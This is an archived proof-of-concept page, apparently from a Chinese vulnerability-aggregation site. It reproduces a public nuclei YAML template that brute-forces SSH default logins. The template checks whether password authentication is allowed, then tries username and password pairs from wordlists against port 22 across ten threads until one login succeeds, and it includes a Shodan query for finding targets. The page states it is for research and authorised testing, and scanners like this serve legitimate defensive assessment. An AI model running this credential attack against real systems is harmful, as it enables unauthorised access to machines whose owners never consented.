---
title: 'ssh-default-logins: SSH - Default Logins'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ssh-default-logins
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/default-logins/ssh-default-logins.yaml
biupoc_url: https://poc.biu.life/ti/s3XaEwLboEj-1yX_h3bJ6jMZyjFvlM_1QMKyPiqn3o-7cSduUgv1VX9ZsKQoYgOj5H-SwY56IWQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/default-logins/ssh-default-logins.yaml
---

# ssh-default-logins: SSH - Default Logins

> 数据来源：[BiuPoC](https://poc.biu.life/ti/s3XaEwLboEj-1yX_h3bJ6jMZyjFvlM_1QMKyPiqn3o-7cSduUgv1VX9ZsKQoYgOj5H-SwY56IWQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ssh-default-logins
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: ssh-default-logins

info:
  name: SSH - Default Logins
  author: tarunKoyalwar
  severity: critical
  metadata:
    max-request: 223
    shodan-query: port:22
  tags: js,ssh,default-login,network,fuzz,vuln

javascript:
  - pre-condition: |
      var m = require("nuclei/ssh");
      var c = m.SSHClient();
      var response = c.ConnectSSHInfoMode(Host, Port);
      // only bruteforce if ssh allows password based authentication
      response["UserAuth"].includes("password")
    code: |
      var m = require("nuclei/ssh");
      var c = m.SSHClient();
      c.Connect(Host,Port,Username,Password);
    args:
      Host: "{{Host}}"
      Port: "22"
      Username: "{{usernames}}"
      Password: "{{passwords}}"
    threads: 10
    attack: pitchfork
    payloads:
      usernames: helpers/wordlists/ssh-users.txt
      passwords: helpers/wordlists/ssh-passwords.txt
    stop-at-first-match: true
    matchers:
      - type: dsl
        dsl:
          - "response == true"
          - "success == true"
        condition: and
# digest: 4b0a004830460221008ecc13572a4f284982e76f56811ea243578007c1cf89abbdd1b4e1b5518bd735022100efe9c4ddf888cc8880366919397edf6efb93aae380c8a4166696557f280af7a6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ssh-default-logins-ssh-default-logins.yaml`](../../pocs/2025/2025_ssh-default-logins-ssh-default-logins.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/default-logins/ssh-default-logins.yaml
